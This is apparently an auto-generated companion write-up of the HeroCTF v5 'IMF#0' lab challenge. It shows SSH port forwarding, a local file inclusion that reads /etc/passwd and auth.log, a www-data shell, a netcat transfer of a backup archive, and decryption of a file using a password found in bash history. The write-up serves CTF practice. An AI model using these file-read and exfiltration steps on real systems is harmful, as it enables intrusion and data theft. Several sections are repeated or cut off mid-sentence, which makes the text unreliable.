# IMF#0: Your mission, should you choose to accept it

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-489FD3AC08A9B802`
> Repository: HeroCTF/HeroCTF_v5
> Original path: System/IMF0/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/System/IMF0/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

The Infamous Mother Fluckers have been hired to take down a guy named Dave. I think his sister's husband's cousin's wife's brother's son had an affaire with our client's wife, and for some reason he want's to take it out on him. But who are we to judge right ? We're getting paid, that's enough for me. I got you a job in the same development start-up as Dave. In fact, you are his team mate. I asked around in some underground circles, and word is on the streets that our guy is selling customer information. If you can get proof of that and send it to his boss, he'll get fired and we'll get paid. I'm counting on you. And keep you eyes opened, you might find some other interseting stuff on the company's network. For this mission, you are bob. Your ssh credentials are bob:password. Enter this password to accept the mission : <REDACTED_FLAG> This message will self-destruct in 5 secon

## Concept

The Infamous Mother Fluckers have been hired to take down a guy named Dave. I think his sister's husband's cousin's wife's brother's son had an affaire with our client's wife, and for some reason he want's to take it out on him. But who are we to judge right ? We're getting paid, that's enough for me. I got you a job in the same development start-up as Dave. In fact, you are his team mate. I asked around in some underground circles, and word is on the streets that our guy is selling customer information. If you can get proof of that and send it to his boss, he'll get fired and we'll get paid. I'm counting on you. And keep you eyes opened, you might find some other interseting stuff on the company's network. For this mission, you are bob. Your ssh credentials are bob:password. Enter this password to accept the mission : <REDACTED_FLAG> This message will self-destruct in 5 secon

## Objective

Reproduce the documented solution for IMF#0: Your mission, should you choose to accept it and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Flag 1
- Flag 2
- Flag 2 (command 2)
- Flag 2 (command 3)

## Tools

curl, netcat, file, john, openssl

## Phases

### flag_recovery: Flag 1

The challenge's description hints towards bug tracking. The welcome note in our home directory states that the company uses YouTrack to track bugs, that it's running on port 8080 and that the credentials are dev:aff6d5527753386eaf09. Let's forward that port to us to access the YouTrack interface. You can now navigate to http://localhost:8080, authenticate, and land on a bug tracking dashboard with a few issues. If you take a look at the issues, you'll notice that one of them holds the flag. If y

```bash
ssh -L 8080:localhost:8080 bob@localhost -p 2222
```

### flag_recovery: Flag 2

The welcome note also mentions a utility that allows to check the backup server's logs. It also mentions that the first backups where made during the administration account setup. Let's try it out. If you went through the closed issues on the you track board, you probably stumbled on this one : The source code is provided. The default behavior is to include the backup log file. However, we can specify a file to include by passing it as a GET parameter. This LFI allows us to read any file that th

Documented artifact:
bob@dev:~$ curl backup
05/11/23|20:24:02 [+] Data copied from dev machine
05/11/23|20:24:02 [+] Data from dev zipped (size:4998014)
05/11/23|20:25:01 [!] Failed to fetch data from dev machine
05/04/23|08:12:02 [+] Data copied from dev machine
05/04/23|08:12:02 [+] Data from dev zipped (size:865509)
...

**Expected:** bob@dev:~$ curl backup?file=/etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Netw
...
www-data@backup:~/html$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@backup:~/html$ cd /backup
cd /backup
bash: cd: /backup: Permission denied
www-data@backup:~/html$ ls -

### flag_recovery: Flag 2 (command 2)

The welcome note also mentions a utility that allows to check the backup server's logs. It also mentions that the first backups where made during the administration account setup. Let's try it out. If you went through the closed issues on the you track board, you probably stumbled on this one : The source code is provided. The default behavior is to include the backup log file. However, we can specify a file to include by passing it as a GET parameter. This LFI allows us to read any file that th

**Expected:** bob@dev:~$ curl backup?file=/etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Netw
...
www-data@backup:~/html$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@backup:~/html$ cd /backup
cd /backup
bash: cd: /backup: Permission denied
www-data@backup:~/html$ ls -

### flag_recovery: Flag 2 (command 3)

The welcome note also mentions a utility that allows to check the backup server's logs. It also mentions that the first backups where made during the administration account setup. Let's try it out. If you went through the closed issues on the you track board, you probably stumbled on this one : The source code is provided. The default behavior is to include the backup log file. However, we can specify a file to include by passing it as a GET parameter. This LFI allows us to read any file that th

Documented artifact:
bob@dev:~$ curl backup?file=/var/log/auth.log
May  4 08:11:38 backup sudo: pam_unix(sudo:session): session closed for user root
May  4 08:11:38 backup sshd[56]: Server listening on 0.0.0.0 port 22.
May  4 08:11:38 backup sshd[56]: Server listening on :: port 22.
May  4 08:12:01 backup CRON[57]: pam_env(cron:session): Unable to open env file: /etc/default/locale: No such file or directory
May  4 08:12:01 backup CRON[57]: pam_unix(cron:session): session opened for user dave(uid=1000) by (uid=0)

**Expected:** bob@dev:~$ curl backup?file=/etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Netw
...
www-data@backup:~/html$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@backup:~/html$ cd /backup
cd /backup
bash: cd: /backup: Permission denied
www-data@backup:~/html$ ls -

### flag_recovery: Flag 3

As stated earlier, the welcome note mentions that the first backups where made during the administration account setup. Let's grab the oldest backup in the folder. We could work with it on this machine, but I'm going to send it to the dev machine where I have a stable ssh access. On dev On backup Once the backup is unzipped, we can start poking around, and for example grep the "password" string. This occurs because the administration password is stored in the configuration in plaintext during th

```bash
ls -alt | grep youtrack | tail -n 1
-rw-rw-r-- 1 dave   dave   691271 May  2 20:31 youtrack-1683836642.zip
```

**Expected:** shows a failure to fetch the data from the app, we can assume that the app restarted at this point, which is why the password will not be found in any other backup.

### flag_recovery: Flag 3 (command 2)

As stated earlier, the welcome note mentions that the first backups where made during the administration account setup. Let's grab the oldest backup in the folder. We could work with it on this machine, but I'm going to send it to the dev machine where I have a stable ssh access. On dev On backup Once the backup is unzipped, we can start poking around, and for example grep the "password" string. This occurs because the administration password is stored in the configuration in plaintext during th

Documented artifact:
bob@dev:/tmp$ nc -l -p 1234 > youtrack-1683836642.zip

**Expected:** shows a failure to fetch the data from the app, we can assume that the app restarted at this point, which is why the password will not be found in any other backup.

### flag_recovery: Flag 3 (command 3)

As stated earlier, the welcome note mentions that the first backups where made during the administration account setup. Let's grab the oldest backup in the folder. We could work with it on this machine, but I'm going to send it to the dev machine where I have a stable ssh access. On dev On backup Once the backup is unzipped, we can start poking around, and for example grep the "password" string. This occurs because the administration password is stored in the configuration in plaintext during th

```bash
nc -w 3 dev 1234 < youtrack-1683836642.zip
```

**Expected:** shows a failure to fetch the data from the app, we can assume that the app restarted at this point, which is why the password will not be found in any other backup.

### flag_recovery: Flag 4

For this final step, the goal is obviously to decipher the randomfile.txt.enc file. It contains some random data, and the name is hinting towards an encrypted file. The challenge is called "*Put the past behind*". If only we could see past commands, and maybe the command used to encrypt the file... Oh wait... The encryption command was: We just have to decode it with the same command, but with the -d flag and by inverting the -in and -out parameters. We have proof that dave sold client informati

```bash
cat /home/dave/.bash_history
whoami
ls
vim randomfile.txt
zip randomfile.zip randomfile.txt
vps={target_ip}
scp randomfile.txt dave@$vps:~/toSendToBuyer.txt
openssl aes-256-cbc -salt -k Sup3r53cr3tP4ssw0rd -in randomfile.txt -out randomfile.txt.enc
ls
rm randomfile.txt randomfile.zip
```

### flag_recovery: Flag 4 (command 2)

For this final step, the goal is obviously to decipher the randomfile.txt.enc file. It contains some random data, and the name is hinting towards an encrypted file. The challenge is called "*Put the past behind*". If only we could see past commands, and maybe the command used to encrypt the file... Oh wait... The encryption command was: We just have to decode it with the same command, but with the -d flag and by inverting the -in and -out parameters. We have proof that dave sold client informati

```bash
openssl aes-256-cbc -salt -k Sup3r53cr3tP4ssw0rd -in randomfile.txt -out randomfile.txt.enc
```

### flag_recovery: Flag 4 (command 3)

For this final step, the goal is obviously to decipher the randomfile.txt.enc file. It contains some random data, and the name is hinting towards an encrypted file. The challenge is called "*Put the past behind*". If only we could see past commands, and maybe the command used to encrypt the file... Oh wait... The encryption command was: We just have to decode it with the same command, but with the -d flag and by inverting the -in and -out parameters. We have proof that dave sold client informati

```bash
openssl aes-256-cbc -d -salt -k Sup3r53cr3tP4ssw0rd -in /home/dave/randomfile.txt.enc -out /home/dave/randomfile.txt
```

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `System/IMF0/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/System/IMF0/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
